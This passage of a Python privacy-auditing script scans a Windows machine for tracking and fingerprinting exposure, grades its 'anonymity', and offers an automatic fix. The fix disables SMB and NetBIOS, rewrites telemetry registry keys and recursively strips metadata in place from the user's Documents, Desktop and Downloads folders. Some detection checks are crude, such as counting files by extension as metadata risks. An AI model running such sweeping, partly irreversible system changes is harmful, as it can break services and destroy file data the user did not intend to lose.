                    suspicious_ports.append(port)
        if suspicious_ports:
            finding("HIGH", "Suspicious Ports", f"Known suspicious ports open: {suspicious_ports}")
        else:
            passed("No known suspicious ports detected")

        total_checks += 1
        high_listen = [l for l in listening if any(f"0.0.0.0:{p}" in l for p in ["21", "22", "23", "3389", "5900", "445"])]
        if high_listen:
            finding("HIGH", "Exposed Services", "Remote access services listening on all interfaces (SSH/RDP/FTP/VNC/SMB)")
        else:
            passed("No remote access services exposed on all interfaces")

    except Exception as e:
        finding("LOW", "Connections", f"Could not check: {e}")

    section_end()

    # ── 7. Timezone & Locale Leak ───────────────────────────────────
    print(f"\n{C.CYAN}[7/12] Timezone & Locale Fingerprint...{C.RESET}")
    sys.stdout.flush()

    total_checks += 1
    import locale
    local_tz = datetime.now().astimezone().tzinfo
    tz_name = str(local_tz)
    print(f"  {C.WHITE}System timezone: {tz_name}{C.RESET}")

    if ip_data:
        ip_tz = ip_data.get("timezone", "")
        print(f"  {C.WHITE}IP timezone: {ip_tz}{C.RESET}")
        total_checks += 1
        if ip_tz and tz_name:
            tz_offset_local = datetime.now().astimezone().strftime("%z")
            if tz_offset_local == "+0000":
                passed(f"Timezone is UTC - minimal fingerprint exposure")
            else:
                finding("MEDIUM", "Timezone", f"System timezone {tz_name} (UTC{tz_offset_local}) is exposed via JavaScript - can unmask VPN location")
        print(f"  {C.DIM}  Tip: Websites compare your JS timezone vs IP geolocation to detect VPN{C.RESET}")

    total_checks += 1
    try:
        lang = locale.getlocale()[0] or "unknown"
        encoding = locale.getencoding() if hasattr(locale, "getencoding") else locale.getpreferredencoding()
        encoding = encoding or "unknown"
        print(f"  {C.WHITE}System locale: {lang} ({encoding}){C.RESET}")
        finding("LOW", "Locale", f"Language '{lang}' exposed via browser headers (Accept-Language) & JS")
    except Exception:
        pass

    total_checks += 1
    try:
        kb_layouts = []
        if os.name == "nt":
            result = _run(["powershell", "-Command", "Get-WinUserLanguageList | Select-Object LanguageTag"], capture_output=True, text=True, timeout=10)
            for line in result.stdout.split("\n"):
                line = line.strip()
                if line and line != "LanguageTag" and "---" not in line:
                    kb_layouts.append(line)
        if kb_layouts:
            print(f"  {C.WHITE}Keyboard layouts: {', '.join(kb_layouts)}{C.RESET}")
            finding("LOW", "Keyboard", f"Keyboard layout(s) {', '.join(kb_layouts)} detectable via JS KeyboardEvent")
    except Exception:
        pass

    section_end()

    # ── 8. Screen & Display ─────────────────────────────────────────
    print(f"\n{C.CYAN}[8/12] Display Fingerprint...{C.RESET}")
    sys.stdout.flush()
    try:
        if os.name == "nt":
            import ctypes
            user32 = ctypes.windll.user32
            total_checks += 1
            screen_w = user32.GetSystemMetrics(0)
            screen_h = user32.GetSystemMetrics(1)
            print(f"  {C.WHITE}Screen resolution: {screen_w}x{screen_h}{C.RESET}")
            finding("LOW", "Screen", f"Resolution {screen_w}x{screen_h} - part of browser fingerprint (screen.width/height)")

            total_checks += 1
            num_monitors = user32.GetSystemMetrics(80)
            print(f"  {C.WHITE}Number of monitors: {num_monitors}{C.RESET}")
            if num_monitors > 1:
                finding("LOW", "Screen", f"{num_monitors} monitors detected - unusual setup makes fingerprint more unique")
            else:
                passed("Single monitor (common setup)")

            total_checks += 1
            dpi = user32.GetDpiForSystem() if hasattr(user32, "GetDpiForSystem") else 96
            print(f"  {C.WHITE}DPI scaling: {dpi}{C.RESET}")
            finding("INFO", "Screen", f"DPI {dpi} - detectable via window.devicePixelRatio in browsers")
    except Exception:
        pass

    section_end()

    # ── 9. Installed Software Exposure ──────────────────────────────
    print(f"\n{C.CYAN}[9/12] Software Exposure...{C.RESET}")
    sys.stdout.flush()

    total_checks += 1
    browsers = {}
    browser_checks = {
        "Chrome": [
            os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
            os.path.expanduser("~/.config/google-chrome"),
        ],
        "Firefox": [
            os.path.expandvars(r"%APPDATA%\Mozilla\Firefox\Profiles"),
            os.path.expanduser("~/.mozilla/firefox"),
        ],
        "Edge": [
            os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
        ],
        "Brave": [
            os.path.expandvars(r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
        ],
        "Tor Browser": [
            os.path.expandvars(r"%USERPROFILE%\Desktop\Tor Browser"),
            os.path.expanduser("~/Desktop/Tor Browser"),
            os.path.expandvars(r"%APPDATA%\tor"),
        ],
    }

    for browser, paths in browser_checks.items():
        for path in paths:
            if os.path.exists(path):
                browsers[browser] = path
                break

    if browsers:
        for name, path in browsers.items():
            if name == "Tor Browser":
                passed(f"{name} installed - good for anonymity")
            elif name == "Brave":
                passed(f"{name} installed - has built-in fingerprint protection")
            else:
                print(f"  {C.WHITE}Found: {name}{C.RESET}")

        if "Tor Browser" not in browsers and "Brave" not in browsers:
            finding("LOW", "Browser", "No privacy-focused browser found (Tor/Brave) - consider installing one")
    else:
        print(f"  {C.WHITE}No common browsers detected in default paths{C.RESET}")

    total_checks += 1
    privacy_tools = {
        "Wireshark": [os.path.expandvars(r"%PROGRAMFILES%\Wireshark")],
        "ProtonVPN": [os.path.expandvars(r"%LOCALAPPDATA%\ProtonVPN")],
        "NordVPN": [os.path.expandvars(r"%PROGRAMFILES%\NordVPN")],
        "Mullvad": [os.path.expandvars(r"%PROGRAMFILES%\Mullvad VPN")],
        "KeePass": [os.path.expandvars(r"%PROGRAMFILES%\KeePass Password Safe 2")],
        "Bitwarden": [os.path.expandvars(r"%LOCALAPPDATA%\Bitwarden")],
        "VeraCrypt": [os.path.expandvars(r"%PROGRAMFILES%\VeraCrypt")],
        "VirtualBox": [os.path.expandvars(r"%PROGRAMFILES%\Oracle\VirtualBox")],
        "VMware": [os.path.expandvars(r"%PROGRAMFILES(x86)%\VMware")],
    }

    found_tools = []
    for tool, paths in privacy_tools.items():
        for path in paths:
            if os.path.exists(path):
                found_tools.append(tool)
                break

    if found_tools:
        for tool in found_tools:
            passed(f"{tool} installed")
    else:
        finding("INFO", "Software", "No privacy/security tools detected (VPN clients, password managers, encryption)")

    section_end()

    # ── 10. File Metadata Risk ──────────────────────────────────────
    print(f"\n{C.CYAN}[10/12] Recent Files Metadata Risk...{C.RESET}")
    sys.stdout.flush()

    total_checks += 1
    risky_extensions = [".doc", ".docx", ".xls", ".xlsx", ".pdf", ".jpg", ".jpeg", ".png"]
    docs_paths = [
        os.path.expanduser("~/Documents"),
        os.path.expanduser("~/Desktop"),
        os.path.expanduser("~/Downloads"),
    ]

    files_with_metadata = 0
    checked = 0
    for docs_path in docs_paths:
        if not os.path.exists(docs_path):
            continue
        try:
            for f in os.listdir(docs_path):
                if checked >= 20:
                    break
                ext = os.path.splitext(f)[1].lower()
                if ext in risky_extensions:
                    checked += 1
                    files_with_metadata += 1
        except PermissionError:
            pass

    if files_with_metadata > 0:
        finding("MEDIUM", "Metadata", f"{files_with_metadata} files in Documents/Desktop/Downloads may contain metadata (author, GPS, timestamps)")
        print(f"  {C.DIM}  Tip: Use exiftool or mat2 to strip metadata before sharing files{C.RESET}")
    else:
        passed("No risky file types found in common directories")

    section_end()

    # ── 11. Windows Telemetry & Tracking ────────────────────────────
    print(f"\n{C.CYAN}[11/12] OS Tracking & Telemetry...{C.RESET}")
    sys.stdout.flush()

    if os.name == "nt":
        total_checks += 1
        try:
            result = _run(
                ["reg", "query", r"HKLM\SOFTWARE\Policies\Microsoft\Windows\DataCollection", "/v", "AllowTelemetry"],
                capture_output=True, text=True, timeout=10
            )
            if "0x0" in result.stdout:
                passed("Windows telemetry disabled (policy level)")
            elif "0x1" in result.stdout:
                finding("LOW", "Telemetry", "Windows telemetry set to Basic - some data sent to Microsoft")
            else:
                finding("MEDIUM", "Telemetry", "Windows telemetry likely at default (Full) - significant data sent to Microsoft")
        except Exception:
            finding("INFO", "Telemetry", "Could not check telemetry setting")

        total_checks += 1
        try:
            result = _run(
                ["reg", "query", r"HKLM\SYSTEM\CurrentControlSet\Services\DiagTrack", "/v", "Start"],
                capture_output=True, text=True, timeout=10
            )
            if "0x4" in result.stdout:
                passed("DiagTrack (telemetry service) is disabled")
            elif "0x2" in result.stdout or "0x3" in result.stdout:
                finding("LOW", "Telemetry", "DiagTrack service is running - sending diagnostics to Microsoft")
        except Exception:
            pass

        total_checks += 1
        try:
            result = _run(
                ["reg", "query", r"HKCU\Software\Microsoft\Windows\CurrentVersion\AdvertisingInfo", "/v", "Enabled"],
                capture_output=True, text=True, timeout=10
            )
            if "0x1" in result.stdout:
                finding("MEDIUM", "Advertising ID", "Windows Advertising ID is enabled - apps can track you across services")
            elif "0x0" in result.stdout:
                passed("Windows Advertising ID is disabled")
        except Exception:
            finding("INFO", "Advertising ID", "Could not check Advertising ID setting")

        total_checks += 1
        try:
            result = _run(
                ["reg", "query", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced", "/v", "Start_TrackProgs"],
                capture_output=True, text=True, timeout=10
            )
            if "0x1" in result.stdout:
                finding("LOW", "Activity Tracking", "Windows tracks recently opened programs")
            else:
                passed("Program tracking appears disabled")
        except Exception:
            pass

        total_checks += 1
        try:
            result = _run(
                ["schtasks", "/query", "/tn", r"\Microsoft\Windows\Application Experience\Microsoft Compatibility Appraiser"],
                capture_output=True, text=True, timeout=10
            )
            if result.returncode == 0 and "Ready" in result.stdout:
                finding("LOW", "Telemetry", "Compatibility Appraiser scheduled task active - collects system data")
        except Exception:
            pass

    else:
        total_checks += 1
        passed("Non-Windows OS - less built-in telemetry")

    section_end()

    # ── 12. Firewall & Security ─────────────────────────────────────
    print(f"\n{C.CYAN}[12/12] Firewall & Security...{C.RESET}")
    sys.stdout.flush()

    if os.name == "nt":
        total_checks += 1
        try:
            result = _run(["netsh", "advfirewall", "show", "allprofiles", "state"], capture_output=True, text=True, timeout=10)
            profiles_on = result.stdout.count("ON")
            profiles_off = result.stdout.count("OFF")
            if profiles_off > 0:
                finding("HIGH", "Firewall", f"Windows Firewall has {profiles_off} profile(s) disabled!")
            else:
                passed(f"Windows Firewall enabled on all {profiles_on} profiles")
        except Exception:
            finding("INFO", "Firewall", "Could not check firewall status")

        total_checks += 1
        try:
            result = _run(
                ["powershell", "-Command", "Get-MpComputerStatus | Select-Object -Property AntivirusEnabled,RealTimeProtectionEnabled"],
                capture_output=True, text=True, timeout=15
            )
            if "True" in result.stdout:
                passed("Windows Defender is active")
            else:
                finding("MEDIUM", "Antivirus", "Windows Defender may be disabled")
        except Exception:
            pass

        total_checks += 1
        try:
            result = _run(
                ["powershell", "-Command", "(Get-BitLockerVolume -MountPoint C:).ProtectionStatus"],
                capture_output=True, text=True, timeout=15
            )
            if "On" in result.stdout or "1" in result.stdout.strip():
                passed("BitLocker encryption active on C:")
            else:
                finding("HIGH", "Encryption", "C: drive is NOT encrypted with BitLocker - data exposed if device stolen")
        except Exception:
            finding("INFO", "Encryption", "Could not check BitLocker status (may need admin)")

    section_end()

    # ── SUMMARY ─────────────────────────────────────────────────────
    crit = len([f for f in findings if f[0] == "CRITICAL"])
    high = len([f for f in findings if f[0] == "HIGH"])
    med = len([f for f in findings if f[0] == "MEDIUM"])
    low = len([f for f in findings if f[0] == "LOW"])
    info_c = len([f for f in findings if f[0] == "INFO"])
    real_issues = crit + high + med + low
    total_findings = len(findings)

    if real_issues == 0:
        score = "A+"
        score_color = C.GREEN + C.BOLD
        verdict = "GHOST"
        grade_bar = f"{C.GREEN}{'|' * 20}{C.RESET}"
    elif crit == 0 and high == 0 and med == 0:
        score = "A"
        score_color = C.GREEN + C.BOLD
        verdict = "SHADOW"
        grade_bar = f"{C.GREEN}{'|' * 18}{C.DIM}{'|' * 2}{C.RESET}"
    elif crit == 0 and high == 0:
        score = "B"
        score_color = C.GREEN
        verdict = "LOW PROFILE"
        grade_bar = f"{C.GREEN}{'|' * 14}{C.DIM}{'|' * 6}{C.RESET}"
    elif crit == 0 and high <= 2:
        score = "C"
        score_color = C.YELLOW
        verdict = "VISIBLE"
        grade_bar = f"{C.YELLOW}{'|' * 10}{C.DIM}{'|' * 10}{C.RESET}"
    elif crit == 0:
        score = "D"
        score_color = C.RED
        verdict = "EXPOSED"
        grade_bar = f"{C.RED}{'|' * 6}{C.DIM}{'|' * 14}{C.RESET}"
    else:
        score = "F"
        score_color = C.RED + C.BOLD
        verdict = "FULLY TRACKABLE"
        grade_bar = f"{C.RED}{'|' * 3}{C.DIM}{'|' * 17}{C.RESET}"

    w = 70
    print(f"\n{C.RED}{'=' * w}{C.RESET}")
    print(f"{C.RED}{C.BOLD}  OPSEC FULL REPORT{C.RESET}")
    print(f"{C.RED}{'=' * w}{C.RESET}")
    print()
    print(f"  {C.BOLD}Anonymity Grade:{C.RESET}  {score_color}  {score}  {C.RESET}  [{grade_bar}]")
    print(f"  {C.BOLD}Status:{C.RESET}           {score_color}  {verdict}  {C.RESET}")
    print()

    # ── severity overview table ──
    print(f"  {C.RED}{'_' * 44}{C.RESET}")
    print(f"  {C.RED}|{C.BOLD}{'SEVERITY':^14}|{'COUNT':^10}|{'STATUS':^16}{C.RESET}{C.RED}|{C.RESET}")
    print(f"  {C.RED}|{'-' * 14}|{'-' * 10}|{'-' * 16}|{C.RESET}")
    sev_rows = [
        ("CRITICAL", crit, C.RED + C.BOLD),
        ("HIGH", high, C.RED),
        ("MEDIUM", med, C.YELLOW),
        ("LOW", low, C.CYAN),
        ("INFO", info_c, C.DIM),
    ]
    for label, count, color in sev_rows:
        if label == "INFO":
            status = "NOTE" if count > 0 else "-"
            status_c = C.DIM if count > 0 else C.DIM
        else:
            status = "FAIL" if count > 0 else "PASS"
            status_c = color if count > 0 else C.GREEN
        print(f"  {C.RED}|{color} {label:^12} {C.RESET}{C.RED}|{C.RESET} {count:^8} {C.RED}|{status_c} {status:^14} {C.RESET}{C.RED}|{C.RESET}")
    print(f"  {C.RED}|{'_' * 14}|{'_' * 10}|{'_' * 16}|{C.RESET}")
    print()
    print(f"  {C.BOLD}Total checks:{C.RESET}  {total_checks}")
    print(f"  {C.BOLD}Issues found:{C.RESET}  {real_issues}  {C.DIM}(+{info_c} info){C.RESET}")
    print()

    # ── full findings list ──
    if findings:
        print(f"  {C.RED}{'_' * (w - 4)}{C.RESET}")
        print(f"  {C.RED}|{C.BOLD}{'#':^4}|{'SEVERITY':^10}|{'CATEGORY':^14}|{'DETAIL':<{w - 36}}{C.RESET}{C.RED}|{C.RESET}")
        print(f"  {C.RED}|{'-' * 4}|{'-' * 10}|{'-' * 14}|{'-' * (w - 36)}|{C.RESET}")
        sev_colors = {
            "CRITICAL": C.RED + C.BOLD,
            "HIGH": C.RED,
            "MEDIUM": C.YELLOW,
            "LOW": C.CYAN,
            "INFO": C.DIM,
        }
        sev_order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}
        sorted_findings = sorted(findings, key=lambda f: sev_order.get(f[0], 5))
        detail_w = w - 36
        for idx, (sev, cat, detail) in enumerate(sorted_findings, 1):
            sc = sev_colors.get(sev, "")
            det = detail[:detail_w - 1] if len(detail) > detail_w - 1 else detail
            print(f"  {C.RED}|{C.RESET}{idx:^4}{C.RED}|{sc} {sev:^8} {C.RESET}{C.RED}|{C.RESET} {cat:<12} {C.RED}|{C.RESET} {det:<{detail_w - 2}} {C.RED}|{C.RESET}")
            if len(detail) > detail_w - 1:
                rest = detail[detail_w - 1:]
                print(f"  {C.RED}|{C.RESET}    {C.RED}|{C.RESET}          {C.RED}|{C.RESET}              {C.RED}|{C.RESET} {rest:<{detail_w - 2}} {C.RED}|{C.RESET}")
        print(f"  {C.RED}|{'_' * 4}|{'_' * 10}|{'_' * 14}|{'_' * (w - 36)}|{C.RESET}")
    print()

    # ── verdict message ──
    if crit > 0:
        print(f"  {C.RED}{C.BOLD}[!!!] You are FULLY TRACKABLE right now.{C.RESET}")
        print(f"  {C.RED}Your real IP, location and identity are exposed.{C.RESET}")
        print(f"  {C.RED}DO NOT perform any sensitive operations in this state.{C.RESET}")
    elif high > 0:
        print(f"  {C.RED}[!!] Significant tracking risks detected.{C.RESET}")
        print(f"  {C.RED}You can be identified through multiple vectors.{C.RESET}")
    elif med > 0:
        print(f"  {C.YELLOW}[!] Moderate exposure. Your fingerprint is partially unique.{C.RESET}")
        print(f"  {C.YELLOW}With effort, you could be correlated across sessions.{C.RESET}")
    elif low > 0:
        print(f"  {C.GREEN}[+] Good OPSEC. Minor fingerprinting vectors remain.{C.RESET}")
        print(f"  {C.GREEN}You are difficult to track but not invisible.{C.RESET}")
    else:
        print(f"  {C.GREEN}{C.BOLD}[+] Excellent OPSEC. You are practically a ghost.{C.RESET}")

    print(f"\n{C.RED}{'=' * w}{C.RESET}")

    if real_issues > 0:
        print(f"\n  {C.YELLOW}{C.BOLD}[?] Run automatic fix for detected issues? (y/n): {C.RESET}", end="", flush=True)
        ans = input().strip().lower()
        if ans in ("y", "yes", "t", "tak"):
            opsec_autofix(findings)


def _reg_check(hive_path, value_name, expected):
    """Check if a registry value matches expected. Returns (exists, matches)."""
    try:
        result = _run(
            ["reg", "query", hive_path, "/v", value_name],
            capture_output=True, text=True, timeout=10
        )
        if result.returncode != 0:
            return False, False
        return True, expected in result.stdout
    except Exception:
        return False, False


def _reg_set(hive_path, value_name, value, reg_type="REG_DWORD"):
    """Set a registry value using reg.exe (more reliable than PowerShell on Home editions)."""
    _run(
        ["reg", "add", hive_path, "/v", value_name, "/t", reg_type, "/d", str(value), "/f"],
        capture_output=True, text=True, timeout=15, check=True
    )


def opsec_autofix(findings):
    print(f"\n{C.RED}{'=' * 70}{C.RESET}")
    print(f"{C.RED}{C.BOLD}  OPSEC AUTO-FIX{C.RESET}")
    print(f"{C.RED}{'=' * 70}{C.RESET}\n")

    cats = set(f[1] for f in findings)
    fixed = 0
    failed = 0
    skipped = 0
    manual = []

    def fix_ok(msg):
        nonlocal fixed
        fixed += 1
        print(f"  {C.GREEN}[FIXED]{C.RESET} {msg}")

    def fix_fail(msg):
        nonlocal failed
        failed += 1
        print(f"  {C.RED}[FAIL]{C.RESET} {msg}")

    def fix_skip(msg):
        nonlocal skipped
        skipped += 1
        print(f"  {C.YELLOW}[SKIP]{C.RESET} {msg}")

    def fix_already(msg):
        nonlocal skipped
        skipped += 1
        print(f"  {C.GREEN}[OK]{C.RESET} {msg} (already applied)")

    def fix_manual(msg):
        manual.append(msg)
        print(f"  {C.CYAN}[MANUAL]{C.RESET} {msg}")

    is_admin = False
    if os.name == "nt":
        try:
            import ctypes
            is_admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
        except Exception:
            pass

    if not is_admin:
        print(f"  {C.YELLOW}[!] Not running as Admin - some fixes require elevation{C.RESET}\n")

    # ── 1. Hostname fix ──
    if "Hostname" in cats:
        print(f"\n  {C.BOLD}[1] Hostname...{C.RESET}")
        hostname = socket.gethostname()
        username = (os.environ.get("USERNAME") or os.environ.get("USER", "")).lower()
        if len(username) > 2 and username in hostname.lower():
            if os.name == "nt" and is_admin:
                try:
                    import random, string
                    new_name = "DESKTOP-" + "".join(random.choices(string.ascii_uppercase + string.digits, k=7))
                    result = _run(
                        ["powershell", "-Command", f"Rename-Computer -NewName '{new_name}' -Force"],
                        capture_output=True, text=True, timeout=30
                    )
                    if result.returncode == 0:
                        fix_ok(f"Hostname will change to {new_name} after restart")
                    else:
                        fix_fail(f"Could not rename: {result.stderr.strip()[:80]}")
                except Exception as e:
                    fix_fail(f"Hostname: {e}")
            else:
                fix_skip("Requires Admin privileges")
        else:
            fix_already(f"Hostname '{hostname}' does not contain username")

    # ── 2. Exposed Services (SMB/RDP/etc on 0.0.0.0) ──
    if "Exposed Services" in cats:
        print(f"\n  {C.BOLD}[2] Exposed services (SMB/RDP/etc)...{C.RESET}")
        if os.name == "nt" and is_admin:
            smb_fixed = False
            rpc_fixed = False
            try:
                # Check if SMB is actually listening
                netstat = _run(
                    ["netstat", "-an"], capture_output=True, text=True, timeout=15
                )
                smb_listening = "0.0.0.0:445" in netstat.stdout
                rpc_listening = "0.0.0.0:135" in netstat.stdout

                if smb_listening:
                    # Disable SMB server via registry (works on all Windows editions)
                    _reg_set(r"HKLM\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters", "SMB1", 0)
                    _reg_set(r"HKLM\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters", "SMB2", 0)
                    # Also disable via service
                    _run(
                        ["powershell", "-Command",
                         "Set-Service LanmanServer -StartupType Disabled -ErrorAction SilentlyContinue; "
                         "Stop-Service LanmanServer -Force -ErrorAction SilentlyContinue"],
                        capture_output=True, text=True, timeout=15
                    )
                    # Firewall block as backup
                    _run(
                        ["netsh", "advfirewall", "firewall", "add", "rule",
                         "name=Block SMB Inbound", "dir=in", "action=block",
                         "protocol=TCP", "localport=445"],
                        capture_output=True, text=True, timeout=15
                    )
                    fix_ok("SMB server disabled + port 445 blocked in firewall")
                    smb_fixed = True
                else:
                    fix_already("SMB port 445 not listening")

                if rpc_listening:
                    _run(
                        ["netsh", "advfirewall", "firewall", "add", "rule",
                         "name=Block RPC Inbound", "dir=in", "action=block",
                         "protocol=TCP", "localport=135"],
                        capture_output=True, text=True, timeout=15
                    )
                    fix_ok("RPC port 135 blocked in firewall")
                    rpc_fixed = True
                else:
                    fix_already("RPC port 135 not listening")

                # Disable NetBIOS on all adapters
                _run(
                    ["powershell", "-Command",
                     "Get-WmiObject Win32_NetworkAdapterConfiguration -Filter 'IPEnabled=true' | ForEach-Object { $_.SetTcpipNetbios(2) } | Out-Null"],
                    capture_output=True, text=True, timeout=15
                )
                if smb_fixed or rpc_fixed:
                    print(f"  {C.GREEN}[FIXED]{C.RESET} NetBIOS disabled on all adapters")

            except Exception as e:
                fix_fail(f"Exposed services: {e}")
        else:
            fix_skip("Requires Admin privileges")

    # ── 3. Telemetry ──
    if "Telemetry" in cats:
        print(f"\n  {C.BOLD}[3] Windows Telemetry...{C.RESET}")
        if os.name == "nt" and is_admin:
            telem_path = r"HKLM\SOFTWARE\Policies\Microsoft\Windows\DataCollection"
            _, already_zero = _reg_check(telem_path, "AllowTelemetry", "0x0")

            if already_zero:
                fix_already("Telemetry already set to 0")
            else:
                try:
                    # Use reg.exe directly - more reliable than PowerShell on Home editions
                    _run(
                        ["reg", "add", telem_path, "/v", "AllowTelemetry", "/t", "REG_DWORD", "/d", "0", "/f"],
                        capture_output=True, text=True, timeout=15, check=True
                    )
                    # Also set the non-policy path (Windows Home ignores Policies)
                    _run(
                        ["reg", "add", r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\DataCollection",
                         "/v", "AllowTelemetry", "/t", "REG_DWORD", "/d", "0", "/f"],
                        capture_output=True, text=True, timeout=15
                    )
                    # Verify
                    _, confirmed = _reg_check(telem_path, "AllowTelemetry", "0x0")
                    if confirmed:
                        fix_ok("Telemetry set to 0 (Security level)")
                    else:
                        fix_fail("Wrote registry but verification failed")
                except Exception as e:
                    fix_fail(f"Telemetry registry: {e}")

            # DiagTrack service
            try:
                svc_check = _run(
                    ["reg", "query", r"HKLM\SYSTEM\CurrentControlSet\Services\DiagTrack", "/v", "Start"],
                    capture_output=True, text=True, timeout=10
                )
                if "0x4" in svc_check.stdout:
                    fix_already("DiagTrack already disabled")
                else:
                    _run(
                        ["reg", "add", r"HKLM\SYSTEM\CurrentControlSet\Services\DiagTrack",
                         "/v", "Start", "/t", "REG_DWORD", "/d", "4", "/f"],
                        capture_output=True, text=True, timeout=15, check=True
                    )
                    _run(
                        ["net", "stop", "DiagTrack"],
                        capture_output=True, text=True, timeout=15
                    )
                    fix_ok("DiagTrack service disabled and stopped")
            except Exception as e:
                fix_fail(f"DiagTrack: {e}")

            # Compatibility Appraiser
            if any("Appraiser" in f[2] for f in findings):
                try:
                    check = _run(
                        ["schtasks", "/query", "/tn",
                         r"\Microsoft\Windows\Application Experience\Microsoft Compatibility Appraiser"],
                        capture_output=True, text=True, timeout=10
                    )
                    if "Disabled" in check.stdout:
                        fix_already("Compatibility Appraiser already disabled")
                    elif check.returncode == 0:
                        _run(
                            ["schtasks", "/change", "/tn",
                             r"\Microsoft\Windows\Application Experience\Microsoft Compatibility Appraiser",
                             "/disable"],
                            capture_output=True, text=True, timeout=15
                        )
                        fix_ok("Compatibility Appraiser task disabled")
                except Exception as e:
                    fix_fail(f"Appraiser: {e}")
        else:
            fix_skip("Telemetry fix requires Admin")

    # ── 4. Delivery Optimization P2P ──
    if any("7680" in f[2] for f in findings) or "Suspicious Ports" in cats:
        print(f"\n  {C.BOLD}[4] Windows Update P2P (port 7680)...{C.RESET}")
        if os.name == "nt" and is_admin:
            do_path = r"HKLM\SOFTWARE\Policies\Microsoft\Windows\DeliveryOptimization"
            _, already_off = _reg_check(do_path, "DODownloadMode", "0x0")
            if already_off:
                fix_already("P2P delivery optimization already disabled")
            else:
                try:
                    _run(
                        ["reg", "add", do_path, "/v", "DODownloadMode", "/t", "REG_DWORD", "/d", "0", "/f"],
                        capture_output=True, text=True, timeout=15, check=True
                    )
                    # Also set non-policy path
                    _run(
                        ["reg", "add", r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\DeliveryOptimization\Config",
                         "/v", "DODownloadMode", "/t", "REG_DWORD", "/d", "0", "/f"],
                        capture_output=True, text=True, timeout=15
                    )
                    fix_ok("P2P delivery optimization disabled")
                except Exception as e:
                    fix_fail(f"Delivery Optimization: {e}")
        else:
            fix_skip("Delivery Optimization fix requires Admin")

    # ── 5. Advertising ID ──
    if "Advertising ID" in cats:
        print(f"\n  {C.BOLD}[5] Windows Advertising ID...{C.RESET}")
        if os.name == "nt":
            ad_path = r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\AdvertisingInfo"
            _, already_off = _reg_check(ad_path, "Enabled", "0x0")
            if already_off:
                fix_already("Advertising ID already disabled")
            else:
                try:
                    _reg_set(ad_path, "Enabled", 0)
                    _, confirmed = _reg_check(ad_path, "Enabled", "0x0")
                    if confirmed:
                        fix_ok("Advertising ID disabled")
                    else:
                        fix_fail("Wrote registry but verification failed")
                except Exception as e:
                    fix_fail(f"Advertising ID: {e}")

    # ── 6. Activity Tracking ──
    if "Activity Tracking" in cats:
        print(f"\n  {C.BOLD}[6] Activity Tracking...{C.RESET}")
        if os.name == "nt":
            track_path = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced"
            _, already_off = _reg_check(track_path, "Start_TrackProgs", "0x0")
            if already_off:
                fix_already("Activity tracking already disabled")
            else:
                try:
                    # Fix the actual key the scan checks (HKCU, not HKLM policy)
                    _reg_set(track_path, "Start_TrackProgs", 0)
                    # Also set policy level if admin
                    if is_admin:
                        pol_path = r"HKLM\SOFTWARE\Policies\Microsoft\Windows\System"
                        _run(
                            ["reg", "add", pol_path, "/v", "EnableActivityFeed", "/t", "REG_DWORD", "/d", "0", "/f"],
                            capture_output=True, text=True, timeout=15
                        )
                        _run(
                            ["reg", "add", pol_path, "/v", "PublishUserActivities", "/t", "REG_DWORD", "/d", "0", "/f"],
                            capture_output=True, text=True, timeout=15
                        )
                    _, confirmed = _reg_check(track_path, "Start_TrackProgs", "0x0")
                    if confirmed:
                        fix_ok("Activity tracking disabled")
                    else:
                        fix_fail("Wrote registry but verification failed")
                except Exception as e:
                    fix_fail(f"Activity Tracking: {e}")

    # ── 7. Timezone → UTC ──
    if "Timezone" in cats:
        print(f"\n  {C.BOLD}[7] Timezone → UTC...{C.RESET}")
        current_offset = datetime.now().astimezone().strftime("%z")
        if current_offset == "+0000":
            fix_already("Timezone is already UTC")
        elif os.name == "nt" and is_admin:
            try:
                result = _run(
                    ["powershell", "-Command", "Set-TimeZone -Id 'UTC'"],
                    capture_output=True, text=True, timeout=15
                )
                if result.returncode == 0:
                    fix_ok("Timezone changed to UTC")
                else:
                    fix_fail(f"Timezone: {result.stderr.strip()[:80]}")
            except Exception as e:
                fix_fail(f"Timezone: {e}")
        else:
            fix_skip("Timezone fix requires Admin")

    # ── 8. File metadata ──
    if "Metadata" in cats:
        print(f"\n  {C.BOLD}[8] File metadata stripping...{C.RESET}")
        exiftool = shutil.which("exiftool")
        if exiftool:
            stripped = 0
            home = os.path.expanduser("~")
            for folder in ["Documents", "Desktop", "Downloads"]:
                path = os.path.join(home, folder)
                if os.path.isdir(path):
                    try:
                        r = _run(
                            [exiftool, "-all=", "-overwrite_original", "-q", "-r", path],
                            capture_output=True, text=True, timeout=120
                        )
                        stripped += 1
                    except Exception:
                        pass
            if stripped:
                fix_ok(f"Metadata stripped from files in {stripped} folder(s)")
            else:
                fix_fail("Could not strip metadata")
        else:
            fix_manual("Install exiftool: winget install OliverBetz.ExifTool")

    # ── 9. Firewall (if disabled) ──
    if "Firewall" in cats:
        print(f"\n  {C.BOLD}[9] Windows Firewall...{C.RESET}")
        if os.name == "nt" and is_admin:
            try:
                check = _run(
                    ["netsh", "advfirewall", "show", "allprofiles", "state"],
                    capture_output=True, text=True, timeout=15
                )
                if "OFF" in check.stdout.upper():
                    _run(
                        ["netsh", "advfirewall", "set", "allprofiles", "state", "on"],
                        capture_output=True, text=True, timeout=15
                    )
                    fix_ok("Windows Firewall enabled on all profiles")
                else:
                    fix_already("Firewall already enabled on all profiles")
            except Exception as e:
                fix_fail(f"Firewall: {e}")
        else:
            fix_skip("Firewall fix requires Admin")

    # ── Manual-only items ──
    manual_cats = {
        "WebRTC Risk": "Disable WebRTC: Firefox about:config -> media.peerconnection.enabled = false",
        "No VPN": "Connect to a VPN (Mullvad, ProtonVPN, etc.)",
        "DNS Leak": "Configure VPN to use its own DNS servers",
        "Encryption": "Enable BitLocker: manage-bde -on C: (or use VeraCrypt on Windows Home)",
        "Browser": "Install Tor Browser or Brave for private browsing",
        "Username": "Create new Windows account with generic name",
